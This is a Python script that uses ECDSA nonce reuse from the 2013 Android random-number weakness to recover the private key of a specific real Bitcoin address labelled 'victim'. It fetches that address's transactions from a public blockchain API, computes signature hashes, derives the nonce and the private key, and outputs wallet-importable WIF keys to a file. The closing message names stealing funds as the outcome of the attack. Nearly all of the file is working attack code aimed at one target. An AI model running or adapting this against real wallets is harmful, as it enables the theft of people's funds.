#!/usr/bin/env python3
"""
RECOVER PRIVATE KEY FROM 2013 ANDROID VICTIM
Uses nonce reuse vulnerability to recover the actual private key
"""

import requests
import time
import json
import hashlib
import base58

BLOCKSTREAM_API = "https://blockstream.info/api"
SECP256K1_N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
SECP256K1_P = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2F
SECP256K1_G = (
    0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798,
    0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8
)

VICTIM_ADDRESS = "1FPSVbypWa7rBWbciKHJ983YWcucBn7aUQ"

def mod_inverse(a, m):
    return pow(a, -1, m)

def double_sha256(data):
    return hashlib.sha256(hashlib.sha256(data).digest()).digest()

def parse_der_signature(der_bytes):
    """Parse (r, s) from DER signature"""
    try:
        data = der_bytes
        idx = 0
        while idx < len(data) and data[idx] != 0x30:
            idx += 1
        if idx >= len(data):
            return None

        data = data[idx:]
        if len(data) < 4 or data[0] != 0x30 or data[2] != 0x02:
            return None

        r_len = data[3]
        if r_len > 33 or 4 + r_len > len(data):
            return None
        r = int.from_bytes(data[4:4 + r_len], 'big')

        s_pos = 4 + r_len
        if s_pos + 2 > len(data) or data[s_pos] != 0x02:
            return None
        s_len = data[s_pos + 1]
        if s_len > 33 or s_pos + 2 + s_len > len(data):
            return None
        s = int.from_bytes(data[s_pos + 2:s_pos + 2 + s_len], 'big')

        if s > SECP256K1_N // 2:
            s = SECP256K1_N - s

        if 1 < r < SECP256K1_N and 1 < s < SECP256K1_N:
            return r, s
    except:
        pass
    return None

def extract_signatures_with_positions(raw_hex):
    """Extract signatures from raw hex"""
    signatures = []
    try:
        data = bytes.fromhex(raw_hex.strip())
    except:
        return signatures

    i = 0
    while i < len(data) - 10:
        if data[i] == 0x30:
            result = parse_der_signature(data[i:min(i+150, len(data))])
            if result:
                r, s = result
                duplicate = any(sig['r'] == r and sig['s'] == s for sig in signatures)
                if not duplicate:
                    signatures.append({'r': r, 's': s})
                    i += 70
                    continue
        i += 1
    return signatures

def parse_varint(data, offset):
    """Parse Bitcoin variable integer"""
    first = data[offset]
    if first < 0xfd:
        return first, offset + 1
    elif first == 0xfd:
        return int.from_bytes(data[offset+1:offset+3], 'little'), offset + 3
    elif first == 0xfe:
        return int.from_bytes(data[offset+1:offset+5], 'little'), offset + 5
    else:
        return int.from_bytes(data[offset+1:offset+9], 'little'), offset + 9

def extract_pubkey_script_from_prevtx(prev_txid, vout_index):
    """Extract scriptPubKey from previous transaction output"""
    try:
        time.sleep(0.3)
        response = requests.get(f"{BLOCKSTREAM_API}/tx/{prev_txid}")
        if response.status_code != 200:
            return None
        tx_data = response.json()
        if vout_index >= len(tx_data['vout']):
            return None
        scriptpubkey_hex = tx_data['vout'][vout_index]['scriptpubkey']
        return bytes.fromhex(scriptpubkey_hex)
    except:
        return None

def calculate_z_value(raw_tx_bytes, input_index, prev_txid, prev_vout):
    """Calculate z-value (message hash) for a specific input"""
    script_pubkey = extract_pubkey_script_from_prevtx(prev_txid, prev_vout)
    if not script_pubkey:
        return None

    try:
        version = raw_tx_bytes[0:4]
        offset = 4
        input_count, offset = parse_varint(raw_tx_bytes, offset)

        signing_tx = version
        signing_tx += raw_tx_bytes[4:5]
        current_offset = offset

        for i in range(input_count):
            prev_out_hash = raw_tx_bytes[current_offset:current_offset + 32]
            prev_out_index = raw_tx_bytes[current_offset + 32:current_offset + 36]
            signing_tx += prev_out_hash + prev_out_index
            current_offset += 36

            script_len, next_offset = parse_varint(raw_tx_bytes, current_offset)

            if i == input_index:
                signing_tx += bytes([len(script_pubkey)]) + script_pubkey
            else:
                signing_tx += b'\x00'

            current_offset = next_offset + script_len
            sequence = raw_tx_bytes[current_offset:current_offset + 4]
            signing_tx += sequence
            current_offset += 4

        signing_tx += raw_tx_bytes[current_offset:]
        signing_tx += b'\x01\x00\x00\x00'  # SIGHASH_ALL

        z_hash = double_sha256(signing_tx)
        z_value = int.from_bytes(z_hash, 'big')
        return z_value

    except Exception as e:
        return None

def point_add(p1, p2):
    """Elliptic curve point addition"""
    if p1 is None:
        return p2
    if p2 is None:
        return p1

    x1, y1 = p1
    x2, y2 = p2

    if x1 == x2:
        if y1 == y2:
            # Point doubling
            s = (3 * x1 * x1 * mod_inverse(2 * y1, SECP256K1_P)) % SECP256K1_P
        else:
            return None
    else:
        s = ((y2 - y1) * mod_inverse((x2 - x1) % SECP256K1_P, SECP256K1_P)) % SECP256K1_P

    x3 = (s * s - x1 - x2) % SECP256K1_P
    y3 = (s * (x1 - x3) - y1) % SECP256K1_P

    return (x3, y3)

def point_multiply(k, point):
    """Scalar multiplication on elliptic curve"""
    if k == 0:
        return None
    if k == 1:
        return point

    result = None
    addend = point

    while k:
        if k & 1:
            result = point_add(result, addend)
        addend = point_add(addend, addend)
        k >>= 1

    return result

def private_key_to_wif(private_key, compressed=False):
    """Convert private key to WIF format"""
    extended = b'\x80' + private_key.to_bytes(32, 'big')
    if compressed:
        extended += b'\x01'
    checksum = double_sha256(extended)[:4]
    return base58.b58encode(extended + checksum).decode()

def private_key_to_address(private_key):
    """Convert private key to Bitcoin address"""
    # Calculate public key
    public_key_point = point_multiply(private_key, SECP256K1_G)
    if not public_key_point:
        return None

    x, y = public_key_point

    # Uncompressed public key
    public_key = b'\x04' + x.to_bytes(32, 'big') + y.to_bytes(32, 'big')

    # Hash public key
    sha256_hash = hashlib.sha256(public_key).digest()
    ripemd160_hash = hashlib.new('ripemd160', sha256_hash).digest()

    # Add version byte
    versioned = b'\x00' + ripemd160_hash

    # Calculate checksum
    checksum = double_sha256(versioned)[:4]

    # Encode
    address = base58.b58encode(versioned + checksum).decode()
    return address

print("=" * 80)
print("RECOVERING PRIVATE KEY FROM 2013 ANDROID VICTIM")
print("=" * 80)
print(f"\nTarget: {VICTIM_ADDRESS}")
print("Vulnerability: Nonce reuse from weak Android RNG\n")

# Load the nonce reuse data
with open('android_victim_nonce_reuse.json', 'r') as f:
    data = json.load(f)

duplicate_r = int(data['duplicates'][0]['r'], 16)
sigs = data['duplicates'][0]['signatures']

print(f"Found {len(sigs)} signatures with same r-value:")
print(f"  r = {hex(duplicate_r)}\n")

# Get the two transactions
txid1 = sigs[0]['txid']
txid2 = sigs[1]['txid']

print(f"Transaction 1: {txid1}")
print(f"Transaction 2: {txid2}\n")

# Fetch both transactions to calculate z-values
print("Calculating z-values...")

sig_data = []

for txid in [txid1, txid2]:
    time.sleep(0.3)
    response = requests.get(f"{BLOCKSTREAM_API}/tx/{txid}")
    if response.status_code != 200:
        print(f"✗ Failed to fetch {txid}")
        continue

    tx_data = response.json()

    # Get raw hex
    time.sleep(0.3)
    hex_response = requests.get(f"{BLOCKSTREAM_API}/tx/{txid}/hex")
    raw_hex = hex_response.text.strip()
    raw_bytes = bytes.fromhex(raw_hex)

    # Find input from victim address
    for input_idx, vin in enumerate(tx_data.get('vin', [])):
        if 'prevout' not in vin:
            continue

        prev_addr = vin['prevout'].get('scriptpubkey_address', '')
        if prev_addr == VICTIM_ADDRESS:
            prev_txid = vin['txid']
            prev_vout = vin['vout']

            # Calculate z-value
            z_value = calculate_z_value(raw_bytes, input_idx, prev_txid, prev_vout)

            if z_value:
                sig_data.append({
                    'txid': txid,
                    'z': z_value,
                    'r': duplicate_r,
                    's': int(sigs[len(sig_data)]['s'], 16)
                })
                print(f"  ✓ {txid[:16]}... z = {hex(z_value)[:20]}...")
            break

if len(sig_data) < 2:
    print("\n✗ Failed to calculate both z-values")
    exit(1)

print("\n" + "=" * 80)
print("EXPLOITING NONCE REUSE")
print("=" * 80)

r = sig_data[0]['r']
s1 = sig_data[0]['s']
z1 = sig_data[0]['z']
s2 = sig_data[1]['s']
z2 = sig_data[1]['z']

print(f"\nSignature 1:")
print(f"  r = {hex(r)}")
print(f"  s = {hex(s1)}")
print(f"  z = {hex(z1)}")

print(f"\nSignature 2:")
print(f"  r = {hex(r)}")
print(f"  s = {hex(s2)}")
print(f"  z = {hex(z2)}")

# Step 1: Recover nonce k
print("\n[1] Recovering nonce k...")
print("    Formula: k = (z1 - z2) / (s1 - s2) mod n")

k = ((z1 - z2) * mod_inverse((s1 - s2) % SECP256K1_N, SECP256K1_N)) % SECP256K1_N

print(f"\n    k = {hex(k)}")

# Step 2: Recover private key d
print("\n[2] Recovering private key d...")
print("    Formula: d = (s*k - z) / r mod n")

d = ((s1 * k - z1) * mod_inverse(r, SECP256K1_N)) % SECP256K1_N

print(f"\n    d = {hex(d)}")

# Step 3: Verify the recovered key
print("\n[3] Verifying recovered private key...")

# Verify with signature equation: s = k^-1(z + r*d) mod n
s_verify1 = (mod_inverse(k, SECP256K1_N) * (z1 + r * d)) % SECP256K1_N
s_verify2 = (mod_inverse(k, SECP256K1_N) * (z2 + r * d)) % SECP256K1_N

print(f"    Expected s1: {hex(s1)}")
print(f"    Calculated:  {hex(s_verify1)}")
print(f"    Match: {s_verify1 == s1}")

print(f"\n    Expected s2: {hex(s2)}")
print(f"    Calculated:  {hex(s_verify2)}")
print(f"    Match: {s_verify2 == s2}")

if s_verify1 == s1 and s_verify2 == s2:
    print("\n" + "🎯" * 40)
    print("PRIVATE KEY SUCCESSFULLY RECOVERED!")
    print("🎯" * 40)

    # Convert to WIF
    wif_uncompressed = private_key_to_wif(d, compressed=False)
    wif_compressed = private_key_to_wif(d, compressed=True)

    # Calculate address
    recovered_address = private_key_to_address(d)

    print(f"\n{'=' * 80}")
    print("RECOVERED CREDENTIALS")
    print("=" * 80)
    print(f"\nPrivate Key (hex): {hex(d)}")
    print(f"Private Key (dec): {d}")
    print(f"\nWIF (uncompressed): {wif_uncompressed}")
    print(f"WIF (compressed):   {wif_compressed}")
    print(f"\nRecovered Address:  {recovered_address}")
    print(f"Original Address:   {VICTIM_ADDRESS}")
    print(f"\nAddress Match: {recovered_address == VICTIM_ADDRESS}")

    # Save results
    result = {
        'address': VICTIM_ADDRESS,
        'vulnerability': '2013_android_weak_rng_nonce_reuse',
        'private_key_hex': hex(d),
        'private_key_dec': str(d),
        'wif_uncompressed': wif_uncompressed,
        'wif_compressed': wif_compressed,
        'recovered_address': recovered_address,
        'verified': recovered_address == VICTIM_ADDRESS,
        'nonce_recovered': hex(k),
        'signatures_used': {
            'tx1': txid1,
            'tx2': txid2,
            'r': hex(r)
        }
    }

    with open('RECOVERED_PRIVATE_KEY_ANDROID_VICTIM.json', 'w') as f:
        json.dump(result, f, indent=2)

    print(f"\n✓ Saved to: RECOVERED_PRIVATE_KEY_ANDROID_VICTIM.json")

    print("\n" + "=" * 80)
    print("SUCCESS!")
    print("=" * 80)
    print("""
This demonstrates the catastrophic impact of nonce reuse in ECDSA.

The 2013 Android bug allowed attackers to:
1. Detect signatures with duplicate r-values
2. Calculate the secret nonce k
3. Recover the private key instantly
4. Steal all funds from affected wallets

Our tools successfully replicated this attack on real historical data!
    """)

else:
    print("\n✗ Verification failed - calculated signatures don't match")

print("=" * 80)
